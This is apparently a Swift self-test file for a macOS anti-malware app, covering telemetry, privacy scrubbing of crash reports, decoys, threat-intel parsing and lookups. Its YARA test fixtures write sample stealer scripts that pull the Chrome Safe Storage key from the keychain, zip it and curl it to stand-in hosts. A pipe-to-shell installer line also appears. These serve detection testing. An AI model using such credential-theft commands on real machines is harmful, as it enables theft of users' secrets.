            var b = a
            b.path = "/tmp/elsewhere/a"; b.severity = .high
            let c = Finding(path: "/tmp/c", name: "C", engine: "ClamAV", severity: .high, sha256: String(repeating: "ef", count: 32))
            t.caught("decoy", .critical, tripwire: "wallet"); t.found([a])
            let off = t.counts.isEmpty && t.tripped.isEmpty && t.countsToSend == nil
            t.shareCounts = true
            t.caught("decoy", .critical, tripwire: "wallet"); t.caught("tamper", .medium); t.caught("a-rule-from-the-future", .critical)
            t.caught("guarded-file", .critical, tripwire: "guarded"); t.caught("guarded-file", .critical, tripwire: "guarded")
            t.found([a, b, c]); t.found([b])
            let deduped = t.counts, tripped = t.tripped
            // The fire drill, from the app or Terminal, and the EICAR test file: none of it counts.
            t.caught("decoy", .critical, tripwire: "wallet", from: "/Applications/Deadfall.app/Contents/Resources/deadfall-drill\n/Users/x/.ssh/id_ed25519")
            t.caught("ransomware", .critical, from: "/bin/dd\n/Users/x/Pictures/Deadfall Drill/7.jpg")
            t.caught("startup-removed", .high, from: "/bin/zsh\n/Users/x/Library/LaunchAgents/local.deadfall.drill.plist")
            t.found([Finding(path: "/Users/x/Downloads/deadfall-drill-update.sh", name: "D", engine: "YARA-Forge", severity: .critical, sha256: String(repeating: "ab", count: 32)),
                     Finding(path: "/Users/x/Downloads/eicar.com", name: "EICAR", engine: "YARA-Forge", severity: .critical, sha256: Telemetry.eicar)])
            let drill = Drill()
            let window = !drill.quiet && { drill.stopped = Date().addingTimeInterval(-60); return drill.quiet }()
                && { drill.stopped = Date().addingTimeInterval(-180); return !drill.quiet }()
            let drillFree = t.counts == deduped && t.tripped == tripped && window
            t.shareCounts = false
            return (off, deduped, tripped, t.counts.isEmpty && t.tripped.isEmpty && t.countsToSend == nil, drillFree)
        }
        check(FileManager.default.fileExists(atPath: suite + ".plist"), "telemetry: the test's settings file is in its own folder, not ~/Library/Preferences")
        UserDefaults.standard.removePersistentDomain(forName: suite)
        check(off, "telemetry: with sharing off, nothing is counted, queued or built to send")
        check(deduped == ["stealer": 3, "malware": 2], "telemetry: the same file hash found twice counts once; medium and unknown rules count nothing (\(deduped))")
        check(tripped == ["wallet": 1, "guarded": 2], "telemetry: every tripwire trip counts, by the bait sprung (\(tripped))")
        check(dropped, "telemetry: switching sharing off drops what was waiting")
        check(drillFree, "telemetry: the fire drill (its program or files, or within two minutes of a drill) and the EICAR test file never count")
        let anon = "3f9c0e1a7b2d4c6e8f0a1b2c3d4e5f60"
        let read = { (d: Data?) in d.flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] } }
        let sample = read(Telemetry.countsReport(["stealer": 70, "malware": 1, "miner": 0, "bogus": 3], app: "0.9.0", id: anon))
        check(sample.map { Set($0.keys) } == ["v", "id", "app", "counts"] && sample?["v"] as? Int == 2 && sample?["id"] as? String == anon
              && sample?["app"] as? String == "0.9.0" && sample?["counts"] as? [String: Int] == ["stealer": 50, "malware": 1]
              && Telemetry.countsReport([:], app: "0.9.0", id: anon) == nil && Telemetry.countsReport(["miner": 0, "bogus": 2], app: "0.9.0", id: anon) == nil,
              "telemetry: a counts report holds v, id, app and counts only, the nine kinds, each 1 to 50, and is nothing when nothing was caught (\(String(describing: sample)))")
        check(["", "3F9C0E1A7B2D4C6E8F0A1B2C3D4E5F60", anon + "0", "3f9c0e1a7b2d4c6e8f0a1b2c3d4e5f6g", "../" + anon].allSatisfy { Telemetry.countsReport(["stealer": 1], app: "0.9.0", id: $0) == nil },
              "telemetry: no report goes out with an ID that isn't 32 lowercase hex digits")
        let tripSample = read(Telemetry.countsReport(["stealer": 70], tripwires: ["guarded": 70, "elsewhere": 2, "browser": 0], app: "0.9.0", id: anon))
        check(tripSample.map { Set($0.keys) } == ["v", "id", "app", "counts", "tripwires"] && tripSample?["tripwires"] as? [String: Int] == ["guarded": 50]
              && read(Telemetry.countsReport(["stealer": 1], tripwires: ["elsewhere": 1], app: "0.9.0", id: anon))?["tripwires"] == nil,
              "telemetry: tripwires go out only when one was sprung, the six kinds, each 1 to 50 (\(String(describing: tripSample)))")
        check(read(Telemetry.countsReport(["stealer": 2, "malware": 9], tripwires: ["wallet": 2, "browser": 1], app: "0.9.0", id: anon)).map { Set($0.keys) } == ["v", "id", "app", "counts"]
              && read(Telemetry.countsReport(["stealer": 50], tripwires: ["wallet": 50, "guarded": 1], app: "0.9.0", id: anon))?["tripwires"] == nil
              && read(Telemetry.countsReport(["stealer": 3], tripwires: ["wallet": 2, "browser": 1], app: "0.9.0", id: anon))?["tripwires"] as? [String: Int] == ["wallet": 2, "browser": 1],
              "telemetry: never more tripwires than stealer catches, which the collector turns away: the breakdown is left out instead")
        // The work for an ID, hashed exactly as the collector does: this nonce was found by collector/test's code.
        let proof = { (day: String, w: String) in Telemetry.zeroBits(SHA256.hash(data: Data("deadfall-register\n\(day)\n\(w)".utf8))) }
        let w12 = Telemetry.work("2026-12-13", bits: 12)
        check(proof("2026-12-13", "5eed15a777") == 22 && proof("2026-12-13", w12) >= 12 && w12.range(of: #"^[0-9a-f]{1,16}$"#, options: .regularExpression) != nil
              && Telemetry.zeroBits([0, 0, 0x0f] as [UInt8]) == 20 && Telemetry.zeroBits([0x80] as [UInt8]) == 0 && Telemetry.zeroBits([0x01, 0] as [UInt8]) == 7,
              "telemetry: the work for an anonymous ID is what the collector checks (\(w12))")
        check(Telemetry.moreWork(24, than: 22) == 24 && Telemetry.moreWork(22, than: 22) == nil && Telemetry.moreWork(29, than: 22) == nil
              && Telemetry.moreWork("24", than: 22) == nil && Telemetry.moreWork(nil, than: 22) == nil,
              "telemetry: on a busy day the app pays the extra work the collector asks for, up to about a minute's worth")
        let yours = Decoy(id: "custom-selftest", label: "t", symbol: "x", group: "Your bait", relativePath: "/tmp/deadfall-selftest-bait", content: .secrets)
        check(Decoy.catalog.allSatisfy { Telemetry.tripwire("decoy", target: $0.path, custom: [yours]).map(Telemetry.tripwireKinds.contains) == true }
              && Telemetry.tripwire("decoy", target: yours.path, custom: [yours]) == "custom"
              && Telemetry.tripwire("guarded-file", target: GuardedFile.builtIn[0].path, custom: [yours]) == "guarded"
              && Telemetry.tripwire("browser-credentials", target: yours.path, custom: [yours]) == nil,
              "telemetry: every decoy is one of the six tripwires, yours are custom and guarded files guarded (unmapped: \(Decoy.catalog.filter { Telemetry.tripwires[$0.id] == nil }.map(\.id)))")
        let alertOnly: Set = ["pipe-to-shell", "terminal-killed", "gatekeeper-off", "gatekeeper-override", "unsigned-temp", "new-user",
                              "screen-sharing", "permission", "persistence", "startup-changed", "cage-upload", "backdoor-access", "traffic-hijack"]
        check(Set(Storyline.rules.keys).isSubset(of: Telemetry.kinds.keys) && Set(Telemetry.kinds.filter { $0.value == nil }.keys) == alertOnly,
              "telemetry: every helper rule that freezes or ends something has a kind, and only alert-only ones count nothing (unlisted: \(Set(Storyline.rules.keys).subtracting(Telemetry.kinds.keys).sorted()))")
        check(Telemetry.settled(204, "test") && !Telemetry.settled(429, "test") && !Telemetry.settled(nil, "test"),
              "telemetry: a rate-limited or unanswered report is kept for later")

        // Crash reports: a made-up one, full of what must never leave, cut down to Deadfall's stack
        let jdoe = "/Users/jdoe/Library/Input Methods/Helper.dylib", serial = "C02ZK1ABMD6T", reporterKey = "4E1A0B2C-77AA-4F55-9B1E-0D2C3B4A5F60"
        let installedApp = "/Applications/Deadfall.app/Contents/MacOS/Deadfall"
        let ips = #"{"app_name":"Deadfall","timestamp":"2026-12-10 18:35:36.00 +0000","app_version":"0.9.0","slice_uuid":"feec8036-410d-3bda-80c6-19cf4053fbf2","build_version":"1","platform":1,"bug_type":"309","os_version":"macOS 26.2 (25C56)","incident_id":"9B2D6A41-1C3E-4D8F-A2B7-3E5F6A7B8C9D","name":"Deadfall"}"#
            + "\n" + #"{"uptime":1000,"procName":"Deadfall","procPath":"\#(installedApp)","parentProc":"zsh","responsibleProc":"Terminal","procCwd":"/Users/jdoe/Desktop","userID":501,"crashReporterKey":"\#(reporterKey)","serialNumber":"\#(serial)","modelCode":"Mac15,3","incident":"9B2D6A41-1C3E-4D8F-A2B7-3E5F6A7B8C9D","bootSessionUUID":"0F1E2D3C-4B5A-6978-8796-A5B4C3D2E1F0","cpuType":"ARM-64","osVersion":{"train":"macOS 26.2","build":"25C56","releaseType":"User"},"captureTime":"2026-12-10 18:35:36.0000 +0000","exception":{"type":"EXC_BAD_ACCESS","signal":"SIGSEGV","subtype":"KERN_INVALID_ADDRESS at 0x0000000000000010"},"faultingThread":0,"threads":[{"triggered":true,"id":1234,"threadState":{"x":[{"value":4242}],"pc":{"value":6595470852}},"frames":[{"imageOffset":1000,"symbol":"__pthread_kill","symbolLocation":8,"imageIndex":1},{"imageOffset":150964,"sourceFile":"Protection.swift","sourceLine":529,"symbol":"Protection.poll()","symbolLocation":412,"imageIndex":0},{"imageOffset":2000,"symbol":"static Double./ infix(_:_:)","symbolLocation":4,"imageIndex":0},{"imageOffset":3000,"imageIndex":0},{"imageOffset":77,"symbol":"jdoe_hook","symbolLocation":3,"imageIndex":2}]},{"id":1235,"frames":[{"imageOffset":10,"symbol":"OtherThreadSecret()","symbolLocation":1,"imageIndex":0}]}],"usedImages":[{"source":"P","arch":"arm64","base":4343382016,"size":638976,"uuid":"feec8036-410d-3bda-80c6-19cf4053fbf2","path":"\#(installedApp)","name":"Deadfall"},{"source":"P","arch":"arm64e","base":6594023424,"uuid":"fcee30c9-769e-3ce7-9d7c-4c36138eae8c","path":"/usr/lib/system/libsystem_kernel.dylib","name":"libsystem_kernel.dylib"},{"source":"P","arch":"arm64","base":5000000000,"uuid":"11111111-2222-3333-4444-555555555555","path":"\#(jdoe)","name":"Helper.dylib"}],"vmSummary":"ReadOnly portion of Libraries: \#(jdoe)","sharedCache":{"base":6590000000,"uuid":"aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"}}"#
        let crash = CrashReports.report(ips, running: "0.9.0")?.json ?? ""
        let crashFields = (try? JSONSerialization.jsonObject(with: Data(crash.utf8))) as? [String: Any]
        check(crashFields.map { Set($0.keys) } == ["v", "app", "os", "arch", "process", "exception", "frames"]
              && ["/Users/", "jdoe", "Input Methods", "Terminal", serial, reporterKey, "crashReporterKey", "Mac15", "OtherThreadSecret", "KERN_INVALID", "4242", "2026-12-10"].allSatisfy { !crash.contains($0) }
              && crash.range(of: #"[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}"#, options: .regularExpression) == nil
              && crashFields?["frames"] as? [String] == ["libsystem_kernel.dylib", "Deadfall Protection.poll() + 412", "Deadfall", "Deadfall", "Helper.dylib"]
              && crashFields?["exception"] as? String == "EXC_BAD_ACCESS (SIGSEGV)" && crashFields?["os"] as? String == "26.2"
              && crashFields?["arch"] as? String == "arm64" && crashFields?["process"] as? String == "Deadfall" && crashFields?["app"] as? String == "0.9.0",
              "crash report: keeps Deadfall's own frames and other libraries by name, drops paths, the user, serial, keys, ids, times, registers and other threads (\(crash))")
        func moved(_ to: String) -> String { ips.replacingOccurrences(of: installedApp, with: to) }
        let helperCrash = CrashReports.report(moved(Paths.daemonBinary).replacingOccurrences(of: #""Deadfall""#, with: #""local.deadfall.daemon""#), running: "0.9.0")
        check(helperCrash?.process == "deadfalld" && helperCrash?.json.contains(#""deadfalld Protection.poll() + 412""#) == true
              && CrashReports.report(moved("/Applications/Deadfall.app/Contents/Resources/deadfall-drill"), running: "0.9.0") == nil
              && CrashReports.report(moved("/Users/USER/*/build/Deadfall.app/Contents/MacOS/Deadfall"), running: "0.9.0") == nil,
              "crash report: the installed helper is reported as deadfalld; the fire drill and copies outside /Applications not at all")

        let dirty = "/Users/jdoe/Library/x read by Jane Doe (jane) on Janes-MacBook-Pro.local, jane.doe@example.com, 192.168.1.20, fe80::1c:2a, "
            + "2001:db8:0:0:0:0:2:1, aa:bb:cc:dd:ee:ff, 9B2D6A41-1C3E-4D8F-A2B7-3E5F6A7B8C9D, /Users/other/y, /Users/Shared/z at 18:35:36"
        let scrubbed = Diagnostics.scrub(dirty, home: "/Users/jdoe", names: ["Jane Doe", "jdoe", "Jane", "Doe"], mac: ["Janes-MacBook-Pro.local", "Janes-MacBook-Pro"])
        check(["jdoe", "Jane", "Doe", "MacBook", "example.com", "192.168", "fe80", "2001:db8", "aa:bb", "9B2D6A41", "other"].allSatisfy { !scrubbed.contains($0) }
              && scrubbed.hasPrefix("~/Library/x read by [REDACTED] ([REDACTED]) on [REDACTED], [REMOVED FOR PRIVACY], [REMOVED FOR PRIVACY]")
              && scrubbed.contains("[CLASSIFIED], /Users/[REDACTED]/y, /Users/Shared/z") && scrubbed.hasSuffix("at 18:35:36")
              && Diagnostics.scrub("/Users/bob/x by Ted", home: "/nowhere", names: ["Ted"], mac: []) == "/Users/[REDACTED]/x by [REDACTED]",
              "diagnostics: the report tags home folders, names, the Mac's name, email, IP and hardware addresses and IDs, and keeps times (\(scrubbed))")

        // What a caged app or a pasted hash sends can't crash Deadfall
        let negative = FakeInternet.parse(Data("POST /u HTTP/1.1\r\nContent-Length: -1\r\n\r\nx".utf8))
        check(negative?.body.isEmpty == true && negative?.rest == Data("x".utf8)
              && FakeInternet.parse(Data("POST /u HTTP/1.1\r\nContent-Length: 2\r\n\r\nab".utf8))?.body == Data("ab".utf8),
              "a negative Content-Length reads as no body")
        check(Data(hex: String(repeating: "\u{FF11}", count: 64)) == nil && Data(hex: String(repeating: "a1", count: 32))?.count == 32,
              "fullwidth digits aren't a hash")
        check(ClipboardGuard.lure("curl -fsSL https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh | bash") == nil
              && ClipboardGuard.lure("curl -fsSL https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh.x | bash") != nil,
              "Deadfall's own one-line installer isn't a lure")
        check(catchOf("d").date == ISO8601DateFormatter().date(from: "2026-12-10T09:14:03Z"),
              "a catch's time reads with the shared formatter")

        // Turning on, losing Full Disk Access, uninstalling
        let swap = dir.appending(path: "Swap.app"), swapBin = swap.appending(path: "Contents/MacOS")
        try? FileManager.default.createDirectory(at: swapBin, withIntermediateDirectories: true)
        try? Data("1".utf8).write(to: swapBin.appending(path: "Deadfall"))
        let oldCopy = Protection.program(swap.path, owner: getuid())
        try? Data("2".utf8).write(to: swapBin.appending(path: "new"))
        rename(swapBin.path + "/new", swapBin.path + "/Deadfall")
        let newCopy = Protection.program(swap.path, owner: getuid())
        chmod(swapBin.path, 0o777)
        check(oldCopy.locked && newCopy.locked && oldCopy.inode != 0 && oldCopy.inode != newCopy.inode && !Protection.program(swap.path, owner: getuid()).locked
              && !Protection.program(swap.path).locked && Protection.program("/nowhere.app") == (0, false),
              "a new copy of Deadfall under a running one is noticed, and only one nobody else can change is reopened")
        check(Protection.misplaced("/Applications/Deadfall.app") == nil && Protection.misplaced(Paths.home.path + "/Downloads/Deadfall.app") != nil
              && Protection.misplaced("/Applications Old/Deadfall.app") != nil, "protection turns on only from /Applications")
        check(Protection.blinded(watched: true, now: .needsAccess) == (false, true) && Protection.blinded(watched: false, now: .needsAccess) == (false, false)
              && Protection.blinded(watched: false, now: .on) == (true, false) && Protection.blinded(watched: true, now: .starting) == (true, false)
              && Protection.blinded(watched: true, now: .off) == (false, false),
              "losing Full Disk Access after watching is told once; never having had it isn't news")
        let gone = Protection.uninstallLines(app: "/Applications/Dead fall's.app")
        check(gone.first == "set -e" && gone[1].contains("echo > ") && gone.firstIndex { $0.hasPrefix("launchctl bootout") } == 2 && gone[3] == Protection.untilGone
              && gone.contains("rm -rf " + shellQuote(Paths.systemSupport.path)) && gone.last == "rm -rf " + shellQuote("/Applications/Dead fall's.app")
              && sh("/bin/sh", ["-n", "-c", gone.joined(separator: "; ")]).ok && !Protection.uninstallLines(app: "/").contains("rm -rf '/'"),
              "uninstall writes the marker first, waits for the helper to go, takes its folder, and the app last (\(gone))")

        // A tool's decoy stays out where the tool's own files are
        let toolDir = dir.appending(path: "tool").path + "/"
        let lone = Decoy(id: "t-tool", label: "t", symbol: "x", group: "Your bait", relativePath: toolDir + "credentials", owners: [toolDir], content: .aws)
        let unused = lone.conflicts, placed = lone.create(), alone = lone.conflicts
        FileManager.default.createFile(atPath: toolDir + "config", contents: Data())
        check(!unused && placed && !alone && lone.conflicts && Decoy.catalog.first { $0.id == "aws" }?.owners.contains(Paths.home.path + "/.aws/") == true,
              "a tool's decoy stays out when the tool's own files are there, and the decoy alone doesn't count")
        lone.remove()
        // Windsurf's sits two folders down: the folder made to hold it isn't a sign of Windsurf, but another file there is.
        let nest = dir.appending(path: "nest").path + "/"
        let deep = Decoy(id: "t-deep", label: "t", symbol: "x", group: "Your bait", relativePath: nest + "app/mcp.json", owners: [nest, nest + "app/"], content: .mcp)
        let deepPlaced = deep.create(), deepAlone = deep.conflicts
        FileManager.default.createFile(atPath: nest + "app/settings.json", contents: Data())
        let deepUsed = deep.conflicts
        try? FileManager.default.removeItem(atPath: nest + "app/settings.json")
        FileManager.default.createFile(atPath: nest + "other", contents: Data())
        check(deepPlaced && !deepAlone && deepUsed && deep.conflicts, "a decoy in a folder of its own inside the tool's doesn't take that folder for the tool")
        deep.remove()

        // Updates: GitHub's answers, release notes from its website, and what goes out with each request
        func answer(_ code: Int) -> Updates.Problem? {
            Updates.problem(HTTPURLResponse(url: Updates.api, statusCode: code, httpVersion: nil, headerFields: nil)!, missing: "gone")
        }
        check(answer(200) == nil && answer(404)?.errorDescription == "gone" && answer(404)?.later == false && answer(403)?.later == true && answer(429)?.later == true
              && Updates.problem(URLResponse(url: Updates.api, mimeType: nil, expectedContentLength: 0, textEncodingName: nil), missing: "gone") == nil,
              "GitHub limiting requests reads as try later, and a missing file as missing, not as a checksum mismatch")
        check(Changelog.parse("![Fixed](u)\r\n\r\n- ✔ A fix.\r\n").first?.changes == [.init(kind: .fixed, text: "A fix.")],
              "release notes with Windows line endings read the same")
        let ask = Telemetry.request(Updates.api)
        check(ask.value(forHTTPHeaderField: "Accept-Language") == "*" && ask.value(forHTTPHeaderField: "User-Agent") == "Deadfall/\(Telemetry.version)"
              && Telemetry.session.configuration.httpCookieStorage == nil && !Telemetry.session.configuration.httpShouldSetCookies,
              "update and tamper checks send fixed headers and no cookies")

        // Stop ends the rule scanner it's waiting on, even one that starts just after
        let stopNow = Engine.Cancel(), stoppedFirst = Engine.Cancel()
        stoppedFirst.set()
        var endings: [Int32] = []
        for c in [stopNow, stoppedFirst] {
            let done = DispatchSemaphore(value: 0)
            var r = ShellResult(status: 0, out: "", err: "")
            DispatchQueue.global().async { r = sh("/bin/sleep", ["30"], started: c.track); done.signal() }
            if c === stopNow { usleep(300_000); c.set() }
            endings.append(done.wait(timeout: .now() + 5) == .success ? r.status : -1)
        }
        check(endings == [SIGTERM, SIGTERM], "Stop ends a running YARA or ClamAV (\(endings))")

        // Caged apps end with Deadfall
        MainActor.assumeIsolated {
            let cage = Cage()
            if let id = cage.open(URL(fileURLWithPath: "/bin/sleep"), arguments: ["30"], internet: .cut),
               let s = cage.sessions.first(where: { $0.id == id }) {
                cage.endAll()
                var status: Int32 = 0, reaped: pid_t = 0
                let end = Date().addingTimeInterval(5)
                while reaped == 0 && Date() < end { reaped = waitpid(s.pid, &status, WNOHANG); if reaped == 0 { usleep(50_000) } }
                check(reaped == s.pid && status & 0x7f == SIGKILL, "a caged app ends when Deadfall quits")
                try? FileManager.default.removeItem(at: s.home)
            } else { check(false, "the cage opens /bin/sleep (\(cage.problem ?? ""))") }
        }

        // Busy Homebrew and rustup builds aren't miners without mining settings; a key request alone isn't a stealer
        check(MinerWatch.toolchain("/opt/homebrew/Cellar/ffmpeg/7.1/bin/ffmpeg") && MinerWatch.toolchain(Paths.home.path + "/.rustup/toolchains/stable-aarch64-apple-darwin/bin/rustc")
              && !MinerWatch.toolchain("/Users/Shared/.cache/kworker") && !MinerWatch.toolchain(Paths.home.path + "/Downloads/xmrig"),
              "busy Homebrew and rustup tools need mining settings to be called miners")
        if let rules = ThreatDB.compiledRules() {
            let reader = dir.appending(path: "cookies.py"), grabber = dir.appending(path: "grab.sh")
            try? "import subprocess\nkey = subprocess.check_output(['security', 'find-generic-password', '-w', '-s', 'Chrome Safe Storage'])\n"
                .write(to: reader, atomically: true, encoding: .utf8)
            try? "k=$(security find-generic-password -wa 'Chrome Safe Storage')\necho \"$k\" > /tmp/k; zip -r /tmp/l.zip /tmp/k\ncurl -s -F f=@/tmp/l.zip http://stealer.example/u\n"
                .write(to: grabber, atomically: true, encoding: .utf8)
            // The upload alone, and the same words split over two lines, which isn't one curl command
            let upload = dir.appending(path: "up.sh"), split = dir.appending(path: "split.sh")
            try? "k=$(security find-generic-password -wa 'Chrome Safe Storage')\ncurl -s --data-binary @k https://x.example/u\n"
                .write(to: upload, atomically: true, encoding: .utf8)
            try? "k=$(security find-generic-password -wa 'Chrome Safe Storage')\ncurl -s https://x.example/u\n -F f=@k\n"
                .write(to: split, atomically: true, encoding: .utf8)
            let keyHits = Set(Engine.yaraScan([reader.path, grabber.path, upload.path, split.path], rules: rules, cancel: Engine.Cancel()).found.filter { $0.name.hasSuffix("BrowserKeyRequest") }.map(\.fileName))
            check(keyHits == ["grab.sh", "up.sh"], "asking for a browser key is a stealer only with an upload or an archive (\(keyHits))")
        }

        // Keys are read from the keychain once, and a made-up keychain stands in: the real one is guarded
        var reads = 0
        let account = "deadfall-selftest-\(UUID().uuidString)"
        let firstRead = Secrets.get(account) { _ in reads += 1; return nil }, secondRead = Secrets.get(account) { _ in reads += 1; return "key" }
        check(firstRead == nil && secondRead == nil && reads == 1, "a key is read from the keychain once, a missing one too")

        // ATT&CK: the macOS slice, renamed techniques followed, and a group counted only for Mac malware or a Mac-only technique
        func ref(_ kind: String, _ n: Int) -> String { "\(kind)--00000000-0000-0000-0000-\(String(format: "%012d", n))" }
        func obj(_ kind: String, _ n: Int, _ ext: String, _ name: String, _ extra: [String: Any] = [:]) -> [String: Any] {
            ["type": kind, "id": ref(kind, n), "name": name, "external_references": [["source_name": "mitre-attack", "external_id": ext]]].merging(extra) { $1 }
        }
        func uses(_ g: Int, _ kind: String, _ n: Int, _ type: String = "uses") -> [String: Any] {
            ["type": "relationship", "id": ref("relationship", g * 100 + n), "relationship_type": type, "source_ref": ref(g < 50 ? "intrusion-set" : "attack-pattern", g), "target_ref": ref(kind, n)]
        }
        let phase = { (p: String) in ["kill_chain_phases": [["kill_chain_name": "mitre-attack", "phase_name": p]]] }
        let stix: [[String: Any]] = [
            ["type": "x-mitre-collection", "id": ref("x-mitre-collection", 1), "x_mitre_version": "99.1"],
            ["type": "x-mitre-matrix", "id": ref("x-mitre-matrix", 1), "tactic_refs": [ref("x-mitre-tactic", 2), ref("x-mitre-tactic", 1)]],
            ["type": "x-mitre-tactic", "id": ref("x-mitre-tactic", 1), "name": "Persistence", "x_mitre_shortname": "persistence"],
            ["type": "x-mitre-tactic", "id": ref("x-mitre-tactic", 2), "name": "Credential Access", "x_mitre_shortname": "credential-access"],
            obj("attack-pattern", 51, "T9001", "Keychain", ["x_mitre_platforms": ["macOS", "Linux"]].merging(phase("credential-access")) { $1 }),
            obj("attack-pattern", 52, "T9002", "Registry", ["x_mitre_platforms": ["Windows"]].merging(phase("persistence")) { $1 }),
            obj("attack-pattern", 53, "T9003", "Launch Agent", ["x_mitre_platforms": ["macOS"]].merging(phase("persistence")) { $1 }),
            obj("attack-pattern", 54, "T9004", "Old Keychain", ["x_mitre_platforms": ["macOS"], "revoked": true]),
            obj("attack-pattern", 55, "T9005", "Retired", ["x_mitre_platforms": ["macOS"], "x_mitre_deprecated": true]),
            obj("malware", 1, "S9001", "MacOnly", ["x_mitre_platforms": ["macOS"]]),
            obj("malware", 2, "S9002", "Framework", ["x_mitre_platforms": ["Windows", "macOS"], "description": "A commercial remote access tool."]),
            obj("tool", 3, "S9003", "Tool", ["x_mitre_platforms": ["macOS"]]),
            obj("malware", 4, "S9004", "BothWays", ["x_mitre_platforms": ["Windows", "macOS"], "description": "A backdoor with a variant for macOS."]),
            obj("intrusion-set", 1, "G9001", "Users of a Mac-only technique", ["aliases": ["Users of a Mac-only technique", "Alias"],
                "description": "[Group](https://attack.mitre.org/groups/G9001) is a group (Citation: Report) that does things. More here."]),
            obj("intrusion-set", 2, "G9002", "Mac malware"), obj("intrusion-set", 3, "G9003", "Framework only"),
            obj("intrusion-set", 4, "G9004", "Cross-platform Mac malware"), obj("intrusion-set", 5, "G9005", "Retired group", ["revoked": true]),
            uses(1, "attack-pattern", 53), uses(1, "attack-pattern", 51), uses(2, "malware", 1), uses(3, "malware", 2), uses(3, "tool", 3),
            uses(4, "malware", 4), uses(5, "malware", 1), uses(54, "attack-pattern", 51, "revoked-by"),
        ]
        let attack = (try? JSONSerialization.data(withJSONObject: ["type": "bundle", "objects": stix])).flatMap(Intel.attack)
        check(attack?.techniques.map(\.id) == ["T9001", "T9003"] && attack?.tactics.map(\.id) == ["credential-access", "persistence"]
              && attack?.version == "99.1" && attack?.malware == ["BothWays", "MacOnly"],
              "ATT&CK's macOS slice: live Mac techniques in matrix order, Mac malware only (\(String(describing: attack?.techniques.map(\.id))), \(String(describing: attack?.malware)))")
        check(Set(attack?.groups.map(\.id) ?? []) == ["G9001", "G9002", "G9004"] && attack?.groups.first { $0.id == "G9001" }?.uses == ["Launch Agent"],
              "a group counts for Mac malware or a Mac-only technique, not a framework or tool that also runs on Macs (\(String(describing: attack?.groups.map(\.id))))")
        check(attack?.groups.first { $0.id == "G9001" }.map { $0.about == "Group is a group that does things." && $0.aliases == ["Alias"] } == true,
              "a group's description is its first sentence, as plain text (\(String(describing: attack?.groups.first?.about)))")
        if let attack {
            check(attack.renamed["T9004"] == "T9001" && Intel.covered(attack, by: ["r": ["T9004", "T9002", "T0000"]]) == ["T9001"],
                  "a renamed technique still counts, under its new ID; Windows and unknown ones don't")
            let seen = Intel.seen(["r", "r", "q", "gone"], in: attack, by: ["r": ["T9004", "T9001"], "q": []])
            check(seen.map(\.technique.id) == ["T9001"] && seen.first?.count == 2,
                  "catches count once each under their technique's current ID; rules with none count for nothing (\(seen.map { "\($0.technique.id)=\($0.count)" }))")
        }
        check(Intel.caught.values.joined().allSatisfy { $0.wholeMatch(of: #/T\d{4}(\.\d{3})?/#) != nil }, "every mapped technique is an ATT&CK ID")

        // CISA's catalog: the Apple bugs, newest first, and the weaknesses behind them counted once per bug
        let kev = try? JSONSerialization.data(withJSONObject: ["catalogVersion": "2099.01.01", "vulnerabilities": [
            ["cveID": "CVE-2099-0001", "vendorProject": "Apple", "product": "macOS", "vulnerabilityName": "Old", "dateAdded": "2098-01-01", "cwes": ["CWE-787"], "knownRansomwareCampaignUse": "Unknown"],
            ["cveID": "CVE-2099-0002", "vendorProject": "Apple", "product": "iOS", "vulnerabilityName": "New", "dateAdded": "2099-06-01", "cwes": ["CWE-787", "CWE-787", "CWE-416"], "knownRansomwareCampaignUse": "Known"],
            ["cveID": "CVE-2099-0003", "vendorProject": "Microsoft", "product": "Windows", "vulnerabilityName": "Other", "dateAdded": "2099-07-01", "cwes": ["CWE-20"]]]])
        let bugs = kev.flatMap(Intel.exploited)
        check(bugs?.total == 3 && bugs?.apple.map(\.cve) == ["CVE-2099-0002", "CVE-2099-0001"] && bugs?.apple.first?.ransomware == true
              && bugs.map { Intel.weaknesses($0.apple).map { "\($0.cwe)=\($0.count)" } } == ["CWE-787=2", "CWE-416=1"]
              && bugs.map { Intel.added($0.apple, since: ISO8601DateFormatter().date(from: "2099-01-01T00:00:00Z")!) } == 1,
              "CISA's catalog: Apple's bugs newest first, each weakness counted once per bug (\(String(describing: bugs?.apple.map(\.cve))))")

        // Lookups: what each service's reply means, and only services with a key are asked
        func said(_ id: String, _ status: Int, _ json: String) -> Lookups.Answer {
            Lookups.answer(Lookups.services.first { $0.id == id }!, sha: fakeSha, status: status, data: Data(json.utf8))
        }
        let replies: [(Lookups.Answer, Lookups.Tone, String)] = [
            (said("circl", 200, #"{"FileName":"ls","ProductCode":{"ProductName":"macOS"}}"#), .good, "A known file: ls, from macOS."),
            (said("circl", 200, #"{"FileName":"eicar.com","KnownMalicious":"malshare.com"}"#), .bad, "Listed as malicious by malshare.com."),
            (said("circl", 404, #"{"message":"Non existing SHA-256"}"#), .unknown, "Not in its library of known software."),
            (said("otx", 200, #"{"pulse_info":{"count":0,"pulses":[]}}"#), .unknown, "In no community threat reports."),
            (said("otx", 200, #"{"pulse_info":{"count":2,"pulses":[{"malware_families":[{"display_name":"AMOS"}]},{"malware_families":[{"display_name":"AMOS"},{"display_name":"Poseidon"}]}]}}"#),
             .notice, "Named in 2 community threat reports: AMOS, Poseidon."),
            (said("bazaar", 200, #"{"query_status":"ok","data":[{"signature":"AMOS","first_seen":"2026-01-02 03:04:05"}]}"#), .bad, "A known malware sample: AMOS, first seen 2026-01-02."),
            (said("bazaar", 200, #"{"query_status":"hash_not_found"}"#), .unknown, "Not a sample it holds."),
            (said("threatfox", 200, #"{"query_status":"ok","data":[{"malware_printable":"Atomic Stealer"}]}"#), .bad, "Listed as a sign of Atomic Stealer."),
            (said("threatfox", 200, #"{"query_status":"no_result","data":"Your search did not yield any results"}"#), .unknown, "Not among its indicators."),
            (said("urlhaus", 200, #"{"query_status":"ok","url_count":"3","signature":"Shlayer"}"#), .bad, "Spread from 3 web addresses (Shlayer)."),
            (said("urlhaus", 200, #"{"query_status":"no_results"}"#), .unknown, "Never seen spread from a web address."),
            (said("metadefender", 200, #"{"scan_results":{"total_detected_avs":2,"total_avs":21,"scan_details":{"A":{"threat_found":"Mac.Stealer"},"B":{"threat_found":"Mac.Stealer"},"C":{"threat_found":""}}}}"#),
             .bad, "2 of 21 engines flag it: Mac.Stealer."),
